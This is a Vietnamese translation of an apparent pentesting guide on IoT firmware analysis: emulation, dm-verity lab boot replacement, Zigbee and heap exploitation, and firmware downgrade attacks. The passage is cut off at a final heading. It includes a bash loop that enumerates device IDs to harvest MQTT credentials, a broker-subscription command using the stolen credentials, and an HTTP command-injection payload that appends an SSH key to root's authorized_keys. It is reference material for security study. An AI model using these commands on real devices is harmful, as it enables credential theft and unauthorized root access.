## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Thu thập cấu hình đám mây và thông tin xác thực MQTT qua token URL được tạo suy ra

Nhiều hub IoT lấy cấu hình riêng cho từng thiết bị từ một điểm cuối đám mây có dạng:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Trong quá trình phân tích firmware, bạn có thể phát hiện `<token>` được tạo cục bộ từ ID thiết bị bằng một khóa bí mật được mã hóa cứng, chẳng hạn như:

- token = MD5( deviceId || STATIC_KEY ) và được biểu diễn dưới dạng hệ thập lục phân viết hoa

Thiết kế này cho phép bất kỳ ai biết deviceId và STATIC_KEY tái tạo URL và lấy cấu hình đám mây, thường làm lộ thông tin xác thực MQTT dạng văn bản thuần và tiền tố chủ đề.

Quy trình thực tế:

1) Trích xuất deviceId từ nhật ký khởi động UART

- Kết nối bộ chuyển đổi UART 3,3 V (TX/RX/GND) và ghi lại nhật ký:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Tìm các dòng hiển thị mẫu URL cấu hình đám mây và địa chỉ broker, chẳng hạn như:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Khôi phục STATIC_KEY và thuật toán token từ firmware

- Nạp các tệp nhị phân vào Ghidra/radare2 và tìm đường dẫn cấu hình ("/pf/") hoặc cách sử dụng MD5.
- Xác nhận thuật toán (ví dụ: MD5(deviceId||STATIC_KEY)).
- Tạo token bằng Bash và chuyển digest sang chữ hoa:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Thu thập cấu hình đám mây và thông tin xác thực MQTT

- Tạo URL rồi lấy JSON bằng curl; phân tích bằng jq để trích xuất các bí mật:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Lạm dụng MQTT dạng văn bản thuần và ACL chủ đề yếu (nếu có)

- Dùng thông tin xác thực đã khôi phục để đăng ký nhận các chủ đề bảo trì và tìm kiếm sự kiện nhạy cảm:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Liệt kê các ID thiết bị có thể dự đoán (ở quy mô lớn, khi được cấp phép)

- Nhiều hệ sinh thái nhúng các byte OUI/nhà cung cấp, sản phẩm và loại thiết bị, theo sau là hậu tố tuần tự.
- Bạn có thể lần lượt thử các ID ứng viên, tạo token và truy xuất cấu hình bằng chương trình:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Ghi chú
- Luôn xin cấp phép rõ ràng trước khi thử liệt kê hàng loạt.
- Khi có thể, hãy ưu tiên mô phỏng hoặc phân tích tĩnh để khôi phục bí mật mà không sửa đổi phần cứng mục tiêu.


Quá trình mô phỏng firmware cho phép **phân tích động** hoạt động của thiết bị hoặc một chương trình riêng lẻ. Cách tiếp cận này có thể gặp trở ngại do phụ thuộc vào phần cứng hoặc kiến trúc, nhưng việc chuyển hệ thống tệp gốc hoặc các tệp nhị phân cụ thể sang thiết bị có kiến trúc và thứ tự byte phù hợp, chẳng hạn như Raspberry Pi, hoặc sang máy ảo dựng sẵn, có thể hỗ trợ việc kiểm thử thêm.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Mô phỏng từng tệp nhị phân riêng lẻ

Khi kiểm tra các chương trình đơn lẻ, điều quan trọng là phải xác định thứ tự byte và kiến trúc CPU của chương trình.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Ví dụ với kiến trúc MIPS

Để mô phỏng một tệp nhị phân cho kiến trúc MIPS, có thể dùng lệnh:

```bash
file ./squashfs-root/bin/busybox
```

Và để cài đặt các công cụ mô phỏng cần thiết:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Với MIPS (big-endian), dùng `qemu-mips`; còn với các tệp nhị phân little-endian, hãy chọn `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Mô phỏng kiến trúc ARM

Với các tệp nhị phân ARM, quy trình tương tự; trình mô phỏng `qemu-arm` được dùng để mô phỏng.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Mô phỏng toàn bộ hệ thống

Các công cụ như [Firmadyne](https://github.com/firmadyne/firmadyne), [Bộ công cụ phân tích firmware](https://github.com/attify/firmware-analysis-toolkit) và những công cụ khác hỗ trợ mô phỏng toàn bộ firmware, tự động hóa quy trình và hỗ trợ phân tích động.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Tái dựng hệ thống tệp gốc đã chia tách và được xác minh để mô phỏng

Nếu superblock SquashFS có thể đọc được nhưng các độ lệch của inode, thư mục hoặc bảng phân mảnh lại không hợp lý, đừng vội vá `unsquashfs`. Hãy dịch ngược tệp nhị phân khởi động sớm và tái tạo đồ thị thiết bị khối mà nó tạo ra: các hệ thống nhúng có thể hiển thị một phân vùng gốc danh nghĩa, nhưng lại tạo hệ thống tệp thực bằng ánh xạ `dm-linear` nối thêm các sector mượn từ một phân vùng khác. Các kiểm tra chỉ dựa trên superblock vẫn có thể thành công ngay cả khi mọi khối siêu dữ liệu tiếp theo đều bị dịch chuyển.<sup>[[11]](#references)</sup>

Giữ nguyên chính xác phép tính số học của firmware. Đặc biệt, hãy xác định độ dài được tính bằng byte, sector 512 byte hay trang 4 KiB; tái hiện các phép dịch bit và cắt cụt theo đúng thứ tự ban đầu; đồng thời tính đến các vùng đuôi phụ thuộc vào bank trong bố cục A/B. Ví dụ, `(partition_bytes >> 12) << 3` trước tiên cắt cụt đến ranh giới 4 KiB rồi mới biểu diễn kết quả theo sector 512 byte; thay bằng `partition_bytes // 512` có thể khiến vùng nối thêm bị dịch chuyển vài kilobyte và làm hỏng toàn bộ các bảng SquashFS phía sau.<sup>[[11]](#references)</sup>

Một quy trình xác thực hữu ích là:<sup>[[11]](#references)</sup>

1. Khôi phục thiết bị nguồn, sector bắt đầu và độ dài của từng đoạn `dm-linear` từ tệp nhị phân verifier/init.
2. Nối hoặc ánh xạ các vùng mà không làm thay đổi quy tắc căn chỉnh.
3. Nếu vẫn không trích xuất được, chỉ tìm trong một phạm vi nhỏ quanh ranh giới dự đoán và yêu cầu có nhiều cấu trúc siêu dữ liệu hợp lệ liên tiếp, thay vì chỉ chấp nhận một superblock có vẻ hợp lý.
4. Chạy `unsquashfs` nguyên bản trên ảnh đã tái dựng; duyệt thành công toàn bộ thư mục và fragment là bằng chứng thuyết phục hơn `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Thay thế dm-verity do nhà phân tích kiểm soát

Khi nhà phân tích kiểm soát kernel QEMU, initramfs và các đĩa ảo, có thể khởi động root đã sửa đổi bằng cách thay PID 1 xác minh của nhà cung cấp bằng một init nhỏ được liên kết tĩnh. Đây là một **thay thế chuỗi khởi động trong phòng thí nghiệm**, không phải phá vỡ dm-verity, chữ ký RSA, Secure Boot hay khóa được niêm phong bằng TPM.<sup>[[11]](#references)</sup>

Init thay thế nên mô phỏng các bước vận hành của quy trình khởi động ban đầu: gắn `devtmpfs`, gọi `setsid()`, kết nối `/dev/console` với các bộ mô tả tệp 0–2, gắn `/proc` và `/sys`, chờ thiết bị khối được cung cấp, gắn root đã chỉnh sửa ở chế độ chỉ đọc, tháo các hệ thống tệp giả của root cũ, chuyển điểm gắn mới sang `/`, gọi `chroot` và `execve()` để chạy `/sbin/init` nguyên bản của firmware. Tháo `/dev`, `/proc` và `/sys` **trước** `MS_MOVE` để tránh vô tình tháo các điểm gắn thuộc root mới.<sup>[[11]](#references)</sup>

Giữ trạng thái thiết bị có thể thay đổi tách biệt với root bất biến đã chỉnh sửa. Một lớp phủ qcow2 có thể giữ nguyên trạng thái LVM của đĩa gốc, trong khi một đĩa virtio chỉ đọc thứ hai cung cấp SquashFS đã chỉnh sửa:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Gỡ lỗi trạng thái ảnh ngoại tuyến

Kiểm tra trạng thái lưu trữ bên ngoài máy khách khi quá trình khởi động chậm, tập lệnh khởi động có tính phá hủy hoặc ghi nhật ký console không đáng tin cậy khiến khó xác định lỗi. Không bao giờ gắn một lớp phủ mà máy ảo đang chạy sử dụng; cung cấp nó bằng `qemu-nbd`, giới hạn việc phát hiện LVM trong phân vùng NBD dự kiến và vô hiệu hóa nhóm ổ đĩa trước khi ngắt kết nối.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Để cô lập lỗi có thể lặp lại, hãy ghi các tệp đánh dấu có dấu thời gian vào một ổ đĩa ghi được ổn định rồi xác minh chúng khi ngoại tuyến; `/dev/kmsg`, FIFO và console tạm thời có thể cho kết quả âm tính giả do giới hạn tốc độ hoặc tiến trình kết thúc sớm. Ngoài ra, hãy so sánh chính xác các giao diện giữa những lớp trước khi thay đổi mã không liên quan: `uname -r` với `/lib/modules/`, các tính năng ext4 trên đĩa với cấu hình kernel, và thế hệ `libGL` của Mesa với ABI trình điều khiển DRI cùng tên trình điều khiển suy ra từ PCI. Một thành phần có thể tồn tại, thậm chí `dlopen()` thành công, nhưng vẫn không sử dụng được vì thành phần tiêu thụ nó yêu cầu ABI khác.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Phân tích động trong thực tế

Ở giai đoạn này, môi trường thiết bị thật hoặc mô phỏng được dùng để phân tích. Điều thiết yếu là duy trì quyền truy cập shell vào hệ điều hành và hệ thống tệp. Mô phỏng có thể không tái hiện chính xác các tương tác với phần cứng, do đó đôi khi cần khởi động lại quá trình mô phỏng. Phân tích nên kiểm tra lại hệ thống tệp, khai thác các trang web và dịch vụ mạng đang lộ ra, đồng thời khảo sát các lỗ hổng của bộ nạp khởi động. Các bài kiểm tra tính toàn vẹn của firmware rất quan trọng để xác định những lỗ hổng cửa hậu tiềm ẩn.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Kỹ thuật phân tích lúc chạy

Phân tích lúc chạy bao gồm tương tác với một tiến trình hoặc tệp nhị phân trong môi trường hoạt động của nó, sử dụng các công cụ như gdb-multiarch, Frida và Ghidra để đặt điểm dừng và xác định lỗ hổng thông qua fuzzing cùng các kỹ thuật khác.

Với các mục tiêu nhúng không có trình gỡ lỗi đầy đủ, **hãy sao chép `gdbserver` được liên kết tĩnh** vào thiết bị rồi kết nối từ xa:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Ánh xạ thông điệp Zigbee / bộ đồng xử lý vô tuyến

Trên các hub IoT, ngăn xếp RF thường được chia giữa một **MCU vô tuyến** và một tiến trình userland Linux. Một quy trình hữu ích là ánh xạ đường đi:<sup>[[8]](#references)</sup>

1. **Khung RF** truyền qua không trung
2. **Bộ phân tích cú pháp phía bộ điều khiển** trên MCU vô tuyến
3. **Văn bản nối tiếp/UART hoặc giao thức TLV** được chuyển tiếp đến Linux (ví dụ `/dev/tty*`)
4. **Bộ điều phối ứng dụng** trong daemon chính
5. **Bộ xử lý / máy trạng thái dành riêng cho giao thức**

Kiến trúc này tạo ra hai mục tiêu dịch ngược thay vì một. Nếu bộ điều khiển chuyển đổi các khung vô tuyến nhị phân thành một giao thức dạng văn bản như `Group,Command,arg1,arg2,...`, hãy khôi phục:

- Các **nhóm thông điệp** và bảng điều phối
- Những thông điệp nào có thể đến từ **mạng** thay vì chính bộ điều khiển
- Các **trường phân biệt chính xác dành riêng cho nhà sản xuất** (ví dụ `manufacturer_code` của Zigbee và `cluster_command` tùy chỉnh)
- Những bộ xử lý nào chỉ có thể được truy cập trong các giai đoạn **ghép nối vào mạng**, khám phá hoặc tải xuống firmware/mô hình

Riêng với Zigbee, hãy thu thập lưu lượng ghép nối và kiểm tra xem thiết bị mục tiêu có còn dựa vào **Khóa liên kết** mặc định `ZigBeeAlliance09` hay không. Nếu có, việc nghe lén lưu lượng ghép nối có thể làm lộ **Khóa mạng**. Mã cài đặt Zigbee 3.0 giúp giảm nguy cơ này, vì vậy hãy ghi nhận liệu thiết bị được kiểm thử có thực sự bắt buộc sử dụng chúng hay không.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Bộ xử lý giao thức dành riêng cho nhà sản xuất và khả năng truy cập bị giới hạn bởi FSM

Các lệnh Zigbee/ZCL dành riêng cho nhà cung cấp thường là mục tiêu tốt hơn các cụm lệnh tiêu chuẩn, vì chúng đi vào **mã phân tích cú pháp tùy chỉnh** và các **FSM** nội bộ có quy trình xác thực ít được thử nghiệm thực tế hơn.<sup>[[8]](#references)</sup>

Quy trình thực tế:

- Dịch ngược bộ điều phối lệnh cho đến khi tìm thấy **bộ xử lý chỉ dành cho nhà cung cấp**.
- Khôi phục các bảng **trạng thái FSM**, **sự kiện**, **điều kiện kiểm tra**, **hành động** và **trạng thái kế tiếp** .
- Xác định **các trạng thái chuyển tiếp** tự động tiến tới trạng thái kế tiếp, cùng các nhánh thử lại/lỗi cuối cùng sẽ đặt lại hoặc giải phóng trạng thái do kẻ tấn công kiểm soát.
- Xác nhận những trao đổi giao thức hợp lệ nào cần thiết để đưa daemon vào trạng thái dễ bị tấn công, thay vì cho rằng trình xử lý có lỗi luôn có thể được gọi.

Với các giao thức nhạy cảm về thời gian, phát lại gói tin bằng một framework Python có thể quá chậm. Cách đáng tin cậy hơn là mô phỏng thiết bị hợp lệ trên phần cứng thực (ví dụ: **nRF52840**) bằng ngăn xếp cấp nhà cung cấp để có thể hiển thị đúng **điểm cuối**, **thuộc tính** và thời điểm ghép nối.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Lớp lỗi tải xuống phân mảnh trong daemon nhúng

Một lớp lỗi firmware thường gặp xuất hiện trong **quá trình tải xuống blob/mô hình/cấu hình phân mảnh**:<sup>[[8]](#references)</sup>

1. **Mảnh đầu tiên** (`offset == 0`) lưu `ctx->total_size` và cấp phát `malloc(total_size)`.
2. Các mảnh tiếp theo chỉ xác thực các trường **cục bộ theo gói tin** do kẻ tấn công kiểm soát, chẳng hạn như `packet_total_size >= offset + chunk_len`.
3. Thao tác sao chép sử dụng `memcpy(&ctx->buffer[offset], chunk, chunk_len)` mà không kiểm tra giới hạn với **kích thước được cấp phát ban đầu**.

Điều này cho phép kẻ tấn công gửi:

- Một mảnh đầu tiên hợp lệ có tổng kích thước khai báo **nhỏ** để buộc cấp phát một vùng heap nhỏ.
- Một mảnh tiếp theo có **độ lệch dự kiến** nhưng `chunk_len` lớn hơn.
- Một kích thước giả mạo cục bộ theo gói tin, thỏa mãn các kiểm tra mới nhưng vẫn gây tràn bộ đệm đã cấp phát ban đầu.

Khi đường thực thi dễ bị tấn công nằm sau logic ghép nối, khai thác lỗ hổng phải bao gồm đủ **mô phỏng thiết bị** để đưa mục tiêu vào trạng thái tải xuống mô hình hoặc blob dự kiến trước khi gửi các mảnh sai định dạng.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Kích hoạt `free()` thông qua giao thức

Trong các daemon nhúng, cách dễ nhất để kích hoạt khai thác siêu dữ liệu heap thường không phải là “chờ dọn dẹp”, mà là **buộc cơ chế xử lý lỗi của chính giao thức hoạt động**:<sup>[[8]](#references)</sup>

- Gửi các mảnh tiếp theo sai định dạng để đẩy FSM vào trạng thái **thử lại** hoặc **lỗi** .
- Vượt ngưỡng thử lại để daemon **đặt lại ngữ cảnh** và giải phóng bộ đệm đã bị làm hỏng.
- Dùng thao tác `free()` có thể dự đoán này để kích hoạt các thủ thuật ở phía bộ cấp phát trước khi tiến trình gặp sự cố vì những nguyên nhân không liên quan.

Cách này đặc biệt hữu ích khi nhắm vào các bộ cấp phát kiểu **musl/uClibc/dlmalloc** trên Linux nhúng, nơi việc làm hỏng siêu dữ liệu chunk có thể biến logic unlink/unbin thành một thủ thuật ghi. Một mẫu ổn định là làm hỏng **trường kích thước** để chuyển hướng quá trình duyệt của bộ cấp phát đến **các chunk giả được bố trí bên trong bộ đệm bị tràn**, thay vì lập tức ghi đè các con trỏ bin thực và làm tiến trình gặp sự cố.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Khai thác nhị phân và bằng chứng khái niệm

Phát triển PoC cho các lỗ hổng đã xác định đòi hỏi hiểu biết sâu về kiến trúc mục tiêu và khả năng lập trình bằng các ngôn ngữ cấp thấp. Các cơ chế bảo vệ thời gian chạy nhị phân hiếm gặp trong hệ thống nhúng, nhưng khi có, có thể cần đến những kỹ thuật như Lập trình hướng trả về (ROP).

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Ghi chú khai thác fastbin của uClibc (Linux nhúng)

- **Fastbin + hợp nhất:** uClibc sử dụng fastbin tương tự glibc. Một lần cấp phát lớn về sau có thể kích hoạt `__malloc_consolidate()`, vì vậy mọi chunk giả phải vượt qua các bước kiểm tra (kích thước hợp lệ, `fd = 0` và các chunk xung quanh được xem là “đang sử dụng”).<sup>[[6]](#references)</sup>
- **Nhị phân không phải PIE dưới ASLR:** nếu ASLR được bật nhưng tệp nhị phân chính là **không phải PIE**, các địa chỉ `.data/.bss` bên trong nhị phân sẽ ổn định. Bạn có thể nhắm đến một vùng vốn đã giống tiêu đề chunk heap hợp lệ để đưa một lần cấp phát fastbin vào **bảng con trỏ hàm**.
- **Ký tự NUL khiến trình phân tích cú pháp dừng:** khi phân tích JSON, một `\x00` trong payload có thể làm quá trình phân tích dừng lại, đồng thời giữ lại các byte phía sau do kẻ tấn công kiểm soát để dùng cho stack pivot/chuỗi ROP.
- **Shellcode qua `/proc/self/mem`:** một chuỗi ROP gọi `open("/proc/self/mem")`, `lseek()` và `write()` có thể ghi shellcode có thể thực thi vào một vùng ánh xạ đã biết rồi nhảy đến đó.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Các hệ điều hành được chuẩn bị sẵn để phân tích firmware

Các hệ điều hành như [AttifyOS](https://github.com/adi0x90/attifyos) và [EmbedOS](https://github.com/scriptingxss/EmbedOS) cung cấp môi trường được cấu hình sẵn để kiểm thử bảo mật firmware, với các công cụ cần thiết.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Các hệ điều hành được chuẩn bị sẵn để phân tích firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS là một bản phân phối nhằm hỗ trợ bạn đánh giá bảo mật và kiểm thử xâm nhập các thiết bị Internet vạn vật (IoT). Hệ điều hành này giúp bạn tiết kiệm nhiều thời gian nhờ cung cấp môi trường được cấu hình sẵn, tích hợp mọi công cụ cần thiết.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): Hệ điều hành kiểm thử bảo mật hệ thống nhúng dựa trên Ubuntu 18.04, được cài sẵn các công cụ kiểm thử bảo mật firmware.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Tấn công hạ cấp firmware và cơ chế cập nhật không an toàn

Ngay cả khi nhà cung cấp triển khai kiểm tra chữ ký mật mã cho các ảnh firmware, **biện pháp bảo vệ chống quay lui phiên bản (hạ cấp) thường bị bỏ qua**. Khi bộ nạp khởi động hoặc bộ nạp khôi phục chỉ xác minh chữ ký bằng khóa công khai được nhúng nhưng không đối chiếu *phiên bản* (hoặc bộ đếm đơn điệu) của ảnh đang được nạp, kẻ tấn công có thể cài đặt hợp lệ một **firmware cũ hơn, có lỗ hổng nhưng vẫn mang chữ ký hợp lệ** , qua đó đưa trở lại các lỗ hổng đã được vá.<sup>[[4]](#references)</sup>

Quy trình tấn công thường gặp:

1. **Lấy một ảnh đã ký phiên bản cũ**
   * Tải ảnh từ cổng tải xuống công khai, CDN hoặc trang hỗ trợ của nhà cung cấp.
   * Trích xuất ảnh từ các ứng dụng di động/máy tính đi kèm (ví dụ: trong APK Android, tại `assets/firmware/`).
   * Lấy ảnh từ các kho lưu trữ của bên thứ ba như VirusTotal, kho lưu trữ Internet, diễn đàn, v.v.
2. **Tải lên hoặc cung cấp ảnh cho thiết bị** qua bất kỳ kênh cập nhật nào đang được mở:
   * Giao diện web, API của ứng dụng di động, USB, TFTP, MQTT, v.v.
   * Nhiều thiết bị IoT tiêu dùng cung cấp các điểm cuối HTTP(S) *không yêu cầu xác thực* , chấp nhận blob firmware được mã hóa Base64, giải mã ở phía máy chủ rồi kích hoạt quá trình khôi phục/nâng cấp.
3. Sau khi hạ cấp, hãy khai thác một lỗ hổng đã được vá trong bản phát hành mới hơn (ví dụ: bộ lọc chèn lệnh được bổ sung sau này).
4. Nếu muốn, hãy nạp lại ảnh mới nhất hoặc tắt cập nhật để tránh bị phát hiện sau khi đã thiết lập được cơ chế duy trì quyền truy cập.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Ví dụ: Chèn lệnh sau khi hạ cấp

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

Trong firmware dễ bị tấn công (đã hạ cấp), tham số `md5` được nối trực tiếp vào một lệnh shell mà không được làm sạch, cho phép chèn các lệnh tùy ý (ở đây là bật quyền truy cập root bằng SSH key). Các phiên bản firmware mới hơn đã bổ sung bộ lọc ký tự cơ bản, nhưng việc không có cơ chế bảo vệ chống hạ cấp khiến bản sửa lỗi trở nên vô nghĩa.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Trích xuất firmware từ ứng dụng di động

Nhiều nhà cung cấp đóng gói toàn bộ ảnh firmware bên trong ứng dụng di động đi kèm để ứng dụng có thể cập nhật thiết bị qua Bluetooth/Wi-Fi. Các gói này thường được lưu trữ không mã hóa trong APK/APEX tại những đường dẫn như `assets/fw/` hoặc `res/raw/`. Các công cụ như `apktool`, `ghidra`, hoặc thậm chí `unzip` thông thường cho phép bạn trích xuất ảnh đã ký mà không cần chạm vào phần cứng thực tế.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Vượt qua cơ chế chống quay lui chỉ có trong trình cập nhật ở thiết kế khe A/B

Một số nhà cung cấp có triển khai **cơ chế tăng cấp chống hạ cấp**, nhưng chỉ trong logic của *trình cập nhật* (ví dụ: quy trình UDS qua CAN, lệnh khôi phục hoặc tác tử OTA ở không gian người dùng). Nếu sau đó **bootloader** chỉ kiểm tra chữ ký/CRC của ảnh và tin cậy bảng phân vùng hoặc siêu dữ liệu khe, thì vẫn có thể vượt qua cơ chế bảo vệ chống quay lui.<sup>[[7]](#references)</sup>

Thiết kế yếu thường gặp:

- Siêu dữ liệu firmware chứa cả thông tin mô tả phiên bản lẫn **cơ chế tăng cấp bảo mật** / bộ đếm đơn điệu.
- Trình cập nhật so sánh mức tăng cấp của ảnh với một giá trị được lưu trong bộ nhớ lưu trữ lâu dài và từ chối các ảnh đã ký cũ hơn.
- Bootloader **không** phân tích cơ chế tăng cấp đó mà chỉ xác minh tiêu đề, CRC và chữ ký trước khi khởi động khe được chọn.
- Việc kích hoạt khe được lưu riêng trong bảng phân vùng hoặc bộ đếm thế hệ theo từng khe và **không được ràng buộc bằng mật mã** với hàm băm chính xác của firmware đã được xác thực.

Điều này tạo ra khả năng **xác thực một ảnh / khởi động một ảnh khác** trong các hệ thống hai khe. Nếu kẻ tấn công có thể khiến trình cập nhật đánh dấu khe B làm mục tiêu khởi động tiếp theo bằng một ảnh đã ký hiện hành, rồi ghi đè khe B trước khi khởi động lại, bootloader vẫn có thể khởi động ảnh đã bị hạ cấp vì nó chỉ tin cậy siêu dữ liệu khe đã được ghi nhận.

Cách thức khai thác phổ biến:

1. Tải firmware **hiện hành đã ký** lên khe không hoạt động rồi chạy quy trình xác thực/chuyển đổi thông thường để bố cục đánh dấu khe đó là khe hoạt động tiếp theo.
2. **Chưa khởi động lại**. Trong cùng phiên, chạy lại quy trình chuẩn bị/xóa khe.
3. Khai thác trạng thái khởi động cũ hoặc logic chọn khe cũ để trình cập nhật xóa **cùng một khe vật lý** vừa được đưa lên làm khe hoạt động.
4. Ghi firmware **cũ hơn nhưng vẫn có chữ ký hợp lệ** vào khe đó.
5. Bỏ qua quy trình xác thực áp dụng cơ chế tăng cấp rồi khởi động lại trực tiếp.
6. Bootloader chọn khe vừa được đưa lên làm khe hoạt động, chỉ xác minh chữ ký/tính toàn vẹn rồi khởi động ảnh cũ.

Những điểm cần tìm khi phân tích ngược cách triển khai cập nhật A/B:

- Việc chọn khe được suy ra từ **các cờ tại thời điểm khởi động** nhưng không được làm mới sau khi chuyển đổi thành công.
- Một quy trình kiểu `prepare_passive_slot()` xóa một khe dựa trên trạng thái cũ thay vì **bố cục đã được xác nhận hiện tại**.
- Một hàm kiểu `part_write_layout()` chỉ tăng **bộ đếm thế hệ** / cờ hoạt động mà không lưu mã băm của ảnh đã được xác thực.
- Các bước kiểm tra ratchet được triển khai trong không gian người dùng hoặc mã cập nhật, nhưng **không** được thực hiện trong ROM / bộ nạp khởi động / các giai đoạn khởi động an toàn.
- Các quy trình xóa hoặc khôi phục vẫn đánh dấu khe là có thể khởi động ngay cả sau khi nội dung của nó đã bị xóa và ghi lại.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Danh sách kiểm tra để đánh giá logic cập nhật

* Quá trình truyền tải/xác thực của *điểm cuối cập nhật* có được bảo vệ đầy đủ (TLS + xác thực) không?
* Thiết bị có so sánh **số phiên bản** hoặc **bộ đếm chống hạ cấp đơn điệu** trước khi flash không?
* Ảnh có được xác minh trong chuỗi khởi động an toàn (ví dụ: chữ ký được mã ROM kiểm tra) không?
* **Bộ nạp khởi động có thực thi cùng một ratchet** như trình cập nhật không, hay chỉ kiểm tra chữ ký/CRC?
* Siêu dữ liệu kích hoạt khe có **được liên kết với bản tóm tắt/mã băm hoặc phiên bản của phần sụn đã xác thực** không, hay khe có thể bị chỉnh sửa sau khi được đưa vào sử dụng?
* Sau khi chuyển khe thành công, thiết bị có bị buộc khởi động lại không, hay các quy trình cập nhật/xóa tiếp theo vẫn có thể được gọi trong cùng phiên?
* Mã ở không gian người dùng có thực hiện thêm các bước kiểm tra tính hợp lệ (ví dụ: sơ đồ phân vùng được phép, số kiểu máy) không?
* Các luồng cập nhật *từng phần* hoặc *sao lưu* có dùng lại cùng logic xác thực không?

> 💡  Nếu thiếu bất kỳ mục nào ở trên, nền tảng có khả năng dễ bị tấn công hạ cấp.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Phần sụn dễ bị tấn công để thực hành

Để thực hành tìm lỗ hổng trong phần sụn, hãy dùng các dự án phần sụn dễ bị tấn công sau đây làm điểm khởi đầu.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Dự án phần sụn bộ định tuyến dễ bị tấn công khét tiếng
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Bộ định tuyến ARM dễ bị tấn công (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Máy ảo Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Thiết bị IoT dễ bị tấn công (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>So sánh một ảnh IoT dễ bị tấn công với bản sao đã được khắc phục

